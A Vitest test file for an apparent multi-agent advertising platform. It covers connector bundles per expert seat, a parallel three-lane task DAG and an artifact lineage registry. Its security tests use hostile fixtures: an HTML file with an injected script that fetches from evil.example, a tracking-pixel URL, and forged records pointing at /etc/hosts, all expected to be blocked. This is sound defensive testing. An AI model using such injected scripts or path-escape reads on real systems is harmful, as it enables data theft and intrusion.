import { randomBytes } from 'node:crypto'
import {
  mkdtempSync,
  mkdirSync,
  realpathSync,
  rmSync,
  statSync,
  symlinkSync,
  unlinkSync,
  writeFileSync,
} from 'node:fs'
import { tmpdir } from 'node:os'
import { join } from 'node:path'
import { afterEach, describe, expect, it } from 'vitest'

import {
  EXPERT_CONNECTOR_BUNDLES,
  resolveActiveConnectorsForExpert,
  type RegisteredConnectorCandidate,
} from '../src/base/expert-connector-bundles.js'
import { mergeExpertLaneDeliverables } from '../src/domain/deterministic-merger.js'
import {
  buildDeclarativeSeatToolPolicy,
  evaluateProgressiveToolAccess,
} from '../src/host/progressive-tool-disclosure.js'
import {
  AD_AGENT_STAGING_PROPOSAL_TOOL,
  createArtifactLineageRegistry,
  type ArtifactLineageCard,
} from '../src/main/knowledge/artifact-lineage-registry.js'
import {
  createKnowledgeBase,
  readKnowledgeBases,
} from '../src/main/knowledge/knowledge-store.js'
import {
  OFFSCREEN_THUMBNAIL_CSP,
  OFFSCREEN_THUMBNAIL_PARTITION,
  createOffscreenThumbnailWorker,
} from '../src/main/knowledge/offscreen-thumbnail-worker.js'
import { SecurityBoundaryError } from '../src/main/security/artifact-receipt.js'
import {
  ExpertDagError,
  runExpertDagFanOut,
} from '../src/main/session/expert-dag-coordinator.js'
import { openRecallIndexSqlite } from '../src/persistence/recall-index-sqlite.js'

const tempDirs: string[] = []

function makeTempRoot(prefix: string): string {
  const dir = realpathSync.native(mkdtempSync(join(tmpdir(), prefix)))
  tempDirs.push(dir)
  return dir
}

const delay = (ms: number): Promise<void> => new Promise((resolve) => setTimeout(resolve, ms))

afterEach(() => {
  while (tempDirs.length > 0) rmSync(tempDirs.pop()!, { recursive: true, force: true })
})

const SAMPLE_CONNECTORS: readonly RegisteredConnectorCandidate[] = [
  {
    productSlug: 'ad_growth',
    availableToolsets: ['core', 'meta_ops', 'causal_defense', 'creative_compliance', 'omnichannel', 'data_hub_admin'],
    tools: [
      { name: 'ad_growth__ping', toolset: 'core', estimatedTokens: 60 },
      { name: 'ad_growth__scale_meta_campaign', toolset: 'meta_ops', estimatedTokens: 120 },
      { name: 'ad_growth__did_incrementality', toolset: 'causal_defense', estimatedTokens: 110 },
      { name: 'ad_growth__audit_video_claims', toolset: 'creative_compliance', estimatedTokens: 130 },
      { name: 'ad_growth__sync_amazon_creator', toolset: 'omnichannel', estimatedTokens: 125 },
      { name: 'ad_growth__query_warehouse', toolset: 'data_hub_admin', estimatedTokens: 140 },
    ],
  },
  {
    productSlug: 'ad_kb',
    availableToolsets: ['search'],
    tools: [{ name: 'ad_kb__retrieve_sop', toolset: 'search', estimatedTokens: 70 }],
  },
  {
    productSlug: 'unrelated_crm_erp',
    availableToolsets: ['erp'],
    tools: [{ name: 'unrelated_crm_erp__dump_all', toolset: 'erp', estimatedTokens: 900 }],
  },
]

describe('Wave 2 (ADR-0667): SAGE-W2-03 53-Seat Connector Bundles & 3-Lane DAG + SAGE-W2-04 Artifact Lineage', () => {
  it('SAGE-W2-03a: covers all 53 seats and mounts ONLY ad_growth(core,meta_ops,causal_defense) + ad_kb for Meta buyer seat with 0 dormant tokens', () => {
    expect(Object.keys(EXPERT_CONNECTOR_BUNDLES)).toHaveLength(53)

    const metaPlan = resolveActiveConnectorsForExpert({
      seatId: 'sage-expert-agt-032',
      stage: 'execution',
      registeredConnectors: SAMPLE_CONNECTORS,
    })
    expect(metaPlan.seatId).toBe('AGT-032')
    expect(metaPlan.allowedMcpServers).toEqual(['ad_growth', 'ad_kb'])
    expect(metaPlan.dormantConnectorSlugs).toEqual(['unrelated_crm_erp'])
    expect(metaPlan.dormantContextTokenOccupancy).toBe(0)

    const adGrowthMount = metaPlan.activeConnectors.find((c) => c.productSlug === 'ad_growth')!
    expect(adGrowthMount.mountedToolsets).toEqual(['core', 'meta_ops', 'causal_defense'])
    expect(adGrowthMount.exposedToolNames).toEqual([
      'ad_growth__ping',
      'ad_growth__scale_meta_campaign',
      'ad_growth__did_incrementality',
    ])

    // Supply chain seat stays at 0 external connectors during discovery, wakes minimal `core` in execution
    const supplyDiscovery = resolveActiveConnectorsForExpert({
      seatId: 'AGT-016',
      stage: 'discovery',
      registeredConnectors: SAMPLE_CONNECTORS,
    })
    expect(supplyDiscovery.activeConnectors).toHaveLength(0)

    const supplyExec = resolveActiveConnectorsForExpert({
      seatId: 'AGT-016',
      stage: 'execution',
      registeredConnectors: SAMPLE_CONNECTORS,
    })
    expect(supplyExec.activeConnectors.map((c) => c.mountedToolsets)).toEqual([['core']])

    // Progressive Host tool disclosure enforces declarative seat connector bindings
    const hostPolicy = buildDeclarativeSeatToolPolicy('AGT-032', 'execution')
    expect(evaluateProgressiveToolAccess('mcp__ad_growth__scale_meta_campaign', hostPolicy).allowed).toBe(true)
    expect(evaluateProgressiveToolAccess('mcp__unrelated_crm_erp__dump_all', hostPolicy).allowed).toBe(false)
  })

  it('SAGE-W2-03b: executes 3-lane parallel DAG >=55% faster than serial sum, strips tool chatter, and catches scale_up vs <90% inventory conflict', async () => {
    const sageRoot = makeTempRoot('w2-dag-')
    const hmacKey = randomBytes(32)
    const art1 = join(sageRoot, 'lane-ads.json')
    const art2 = join(sageRoot, 'lane-supply.json')
    writeFileSync(art1, '{"roas":3.6}', 'utf8')
    writeFileSync(art2, '{"coveragePct":74}', 'utf8')

    // >3 lanes must be deterministically rejected
    await expect(
      runExpertDagFanOut({
        sharedContext: {},
        lanes: [1, 2, 3, 4].map((n) => ({
          laneId: `l-${String(n)}`,
          seatId: 'AGT-032',
          domain: 'ad_growth',
          objective: 'overflow',
          execute: async () => ({ summary: 'x', recommendation: 'hold' }),
        })),
      }),
    ).rejects.toThrowError(ExpertDagError)

    const sharedContext = { matterId: 'mtr-bfcm', budgetEur: 5000, nested: { market: 'DE' } }
    const report = await runExpertDagFanOut({
      sharedContext,
      registeredConnectors: SAMPLE_CONNECTORS,
      allowedArtifactRoots: [sageRoot],
      receiptSecretKey: hmacKey,
      lanes: [
        {
          laneId: 'lane-1-ads',
          seatId: 'AGT-032',
          domain: 'ad_growth',
          objective: '评估 Meta 扩量空间',
          execute: async (ctx) => {
            expect(Object.isFrozen(ctx.sharedSnapshot)).toBe(true)
            expect(Object.isFrozen(ctx.sharedSnapshot.nested)).toBe(true)
            await delay(95)
            return {
              summary: 'ROAS 达 3.6，建议扩量 +35%',
              recommendation: 'scale_up',
              proposedBudgetDeltaPct: 35,
              artifactPaths: [art1],
              intermediateToolChatter: ['raw tool call 1', 'raw tool call 2'],
              rawScratchpad: 'internal chain of thought',
            }
          },
        },
        {
          laneId: 'lane-2-supply',
          seatId: 'AGT-016',
          domain: 'supply_inventory',
          objective: '核查德国海外仓可售库存覆盖率',
          execute: async () => {
            await delay(95)
            return {
              summary: '德国仓当前库存覆盖率仅 74%，DOS 9.5 天',
              recommendation: 'throttle_down',
              inventoryCoveragePct: 74,
              dosDays: 9.5,
              minSafeDosDays: 14,
              artifactPaths: [art2],
              intermediateToolChatter: ['inventory query trace'],
            }
          },
        },
        {
          laneId: 'lane-3-compliance',
          seatId: 'AGT-044',
          domain: 'creative_compliance',
          objective: '欧盟母婴宣传合规复核',
          execute: async () => {
            await delay(95)
            return {
              summary: '文案无医疗违规承诺',
              recommendation: 'hold',
              p0ComplianceVeto: false,
            }
          },
        },
      ],
    })

    // 3 parallel ~95ms lanes complete in ~95-125ms vs ~285ms serialSumMs (>= 55% faster -> wallClock <= 0.45 * serialSum)
    expect(report.wallClockMs).toBeLessThanOrEqual(report.serialSumMs * 0.45)
    expect(report.strippedToolChatterCount).toBe(4)
    for (const deliv of report.mergeResult.deliverables) {
      expect('intermediateToolChatter' in deliv).toBe(false)
      expect('rawScratchpad' in deliv).toBe(false)
    }
    expect(report.mergeResult.overallDecision).toBe('BLOCKED_BY_CONFLICT')
    expect(report.mergeResult.conflicts.map((c) => c.code)).toContain('CONFLICT_SCALE_VS_LOW_INVENTORY')
    expect(report.mergeResult.allArtifactReceipts).toHaveLength(2)

    // Verify P0 compliance veto & below-margin-floor deterministic conflicts as well
    const extraMerge = mergeExpertLaneDeliverables([
      {
        laneId: 'c1', seatId: 'AGT-044', domain: 'creative_compliance',
        summary: '含未证实医疗治愈宣称', recommendation: 'rework_creative',
        p0ComplianceVeto: true, complianceReasons: ['禁用词: 100% 治愈乳腺炎'], artifactReceipts: [],
      },
      {
        laneId: 'f1', seatId: 'AGT-041', domain: 'finance_margin',
        summary: '叠加折扣后净利率仅 8.2%', recommendation: 'reprice',
        netMarginPct: 8.2, marginFloorPct: 15, artifactReceipts: [],
      },
    ])
    expect(extraMerge.conflicts.map((c) => c.code)).toEqual([
      'CONFLICT_LAUNCH_VS_COMPLIANCE_VETO',
      'CONFLICT_PRICE_BELOW_MARGIN_FLOOR',
    ])
  })

  it('SAGE-W2-04: blocks forged /etc/hosts & tampered artifacts, reconciles live counts 1:1 on delete/tamper, promotes to KB & renders 0600 zero-network thumbnails', async () => {
    const sageRoot = makeTempRoot('w2-lineage-')
    const hmacKey = randomBytes(32)
    const recall = openRecallIndexSqlite({ sageRoot })
    try {
      const kbCreated = createKnowledgeBase(sageRoot, {
        name: '德国站核心战报库',
        scope: 'user',
        workspaceRefs: [],
      })
      expect(kbCreated.state).toBe('saved')
      const baseId = kbCreated.state === 'saved' ? kbCreated.baseId : 'kb-fallback'

      const artDir = join(sageRoot, 'matters', 'mtr-99', 'artifacts')
      mkdirSync(artDir, { recursive: true })
      const file1 = join(artDir, 'report-1.csv')
      const file2 = join(artDir, 'report-2.html')
      const file3 = join(artDir, 'report-3.md')
      writeFileSync(file1, 'sku,tcpl,roas\nSKU-01,41.83,3.42\n', 'utf8')
      writeFileSync(file2, '<html><body><h1>Battle Report</h1><script>fetch("https://evil.example/x")</script></body></html>', 'utf8')
      writeFileSync(file3, '# Q4 Strategy\nKeep GWP margin anchor above 18%.', 'utf8')

      const registry = createArtifactLineageRegistry({ sageRoot, secretKey: hmacKey })
      const c1 = registry.registerDeliverable({
        artifactId: 'ART-001', matterId: 'mtr-99', skuCode: 'SKU-01', market: 'DE',
        expertId: 'AGT-032', title: 'CSV 投放明细', filePath: file1, baseId, recallStore: recall,
        inputFilesSha256: ['1'.repeat(64)],
        mcpReceipts: [{ callId: 'call-1', connectorSlug: 'ad_growth', toolName: 'ad_growth__export' }],
      })
      registry.registerDeliverable({
        artifactId: 'ART-002', matterId: 'mtr-99', skuCode: 'SKU-01', market: 'DE',
        expertId: 'AGT-032', title: 'HTML 战报', filePath: file2, baseId, recallStore: recall,
      })
      registry.registerDeliverable({
        artifactId: 'ART-003', matterId: 'mtr-99', skuCode: 'SKU-01', market: 'DE',
        expertId: 'AGT-032', title: 'MD 策略卡', filePath: file3, baseId, recallStore: recall,
      })

      // Initial reconciliation: 3 live verified disk artifacts -> 1:1 count === 3
      const r0 = registry.reconcileKnowledgeAndMatterCounts({ recallStore: recall })
      expect(r0.trueDocumentCount).toBe(3)
      const kb0 = readKnowledgeBases(sageRoot)
      expect(kb0.state === 'read' ? kb0.bases[0]!.documentCount : -1).toBe(3)

      // Forged SQLite/lineage record pointing to `/etc/hosts` MUST be 100% blocked
      const forgedHostsCard: ArtifactLineageCard = {
        ...c1,
        artifactId: 'ART-FORGED',
        filePath: '/etc/hosts',
      }
      expect(() => registry.openVerifiedLineageArtifact(forgedHostsCard)).toThrowError(SecurityBoundaryError)
      expect(() => registry.openVerifiedLineageArtifact(forgedHostsCard)).toThrow(/ERR_PATH_JAIL_ESCAPE/u)

      // Symlink replacement & forged HMAC signature are also blocked
      const symPath = join(artDir, 'sym-report.csv')
      symlinkSync(file1, symPath)
      expect(() =>
        registry.openVerifiedLineageArtifact({ ...c1, filePath: symPath }),
      ).toThrow(/ERR_ARTIFACT_SYMLINK_FORBIDDEN/u)
      expect(() =>
        registry.openVerifiedLineageArtifact({ ...c1, receiptSignature: 'f'.repeat(64) }),
      ).toThrow(/ERR_ARTIFACT_RECEIPT_INVALID/u)

      // Offscreen thumbnail worker generates 0600 zero-network preview cards & binds RecallIndexSqlite
      const thumbWorker = createOffscreenThumbnailWorker({ sageRoot })
      const thumb1 = await thumbWorker.generateThumbnail({
        sourceFilePath: file2,
        title: 'HTML 战报 https://tracking.evil.example/pixel.png',
        docId: 'art:ART-001',
        recallStore: recall,
      })
      expect(thumb1.cspApplied).toBe(OFFSCREEN_THUMBNAIL_CSP)
      expect(thumb1.partition).toBe(OFFSCREEN_THUMBNAIL_PARTITION)
      expect(statSync(thumb1.thumbnailAbsPath).mode & 0o777).toBe(0o600)
      expect(recall.getDocument('art:ART-001')?.thumbnailRelPath).toBe(thumb1.thumbnailRelPath)
      await expect(thumbWorker.generateThumbnail({ sourceFilePath: '/etc/hosts' })).rejects.toThrow(/ERR_PATH_JAIL_ESCAPE/u)

      // Promotion & Cross-Repo Ad-Agent Staging Flywheel (requires APPROVED status)
      expect(() => registry.buildAdAgentStagingProposal('ART-001')).toThrow(/ERR_LINEAGE_APPROVAL_REQUIRED/u)
      registry.setApprovalStatus('ART-001', 'APPROVED')
      const stagingProposal = registry.buildAdAgentStagingProposal('ART-001')
      expect(stagingProposal.toolName).toBe(AD_AGENT_STAGING_PROPOSAL_TOOL)
      expect(stagingProposal.requiresUserApproval).toBe(true)
      expect(stagingProposal.arguments.mcp_call_ids).toEqual(['call-1'])

      // Delete file2 on disk and tamper file3 bytes on disk -> count MUST synchronously drop 3 -> 1 (1:1)!
      unlinkSync(file2)
      writeFileSync(file3, '# TAMPERED BYTES ON DISK', 'utf8')
      expect(() => registry.openVerifiedLineageArtifact('ART-003')).toThrow(/ERR_ARTIFACT_SHA256_MISMATCH/u)

      const r1 = registry.reconcileKnowledgeAndMatterCounts({ recallStore: recall })
      expect(r1.trueDocumentCount).toBe(1)
      expect(r1.purgedMissingDocIds).toEqual(['art:ART-002'])
      expect(r1.purgedTamperedDocIds).toEqual(['art:ART-003'])
      const kb1 = readKnowledgeBases(sageRoot)
      expect(kb1.state === 'read' ? kb1.bases[0]!.documentCount : -1).toBe(1)

      // Promote surviving ART-001 into local Knowledge Base -> verified count increments 1 -> 2
      const promoted = registry.promoteDeliverableToKnowledge({
        artifactId: 'ART-001',
        targetBaseId: baseId,
        recallStore: recall,
      })
      expect(promoted.promotedRelPath).toContain('knowledge/promoted/')
      const r2 = registry.reconcileKnowledgeAndMatterCounts({ recallStore: recall })
      expect(r2.trueDocumentCount).toBe(2)
    } finally {
      recall.close()
    }
  })
})
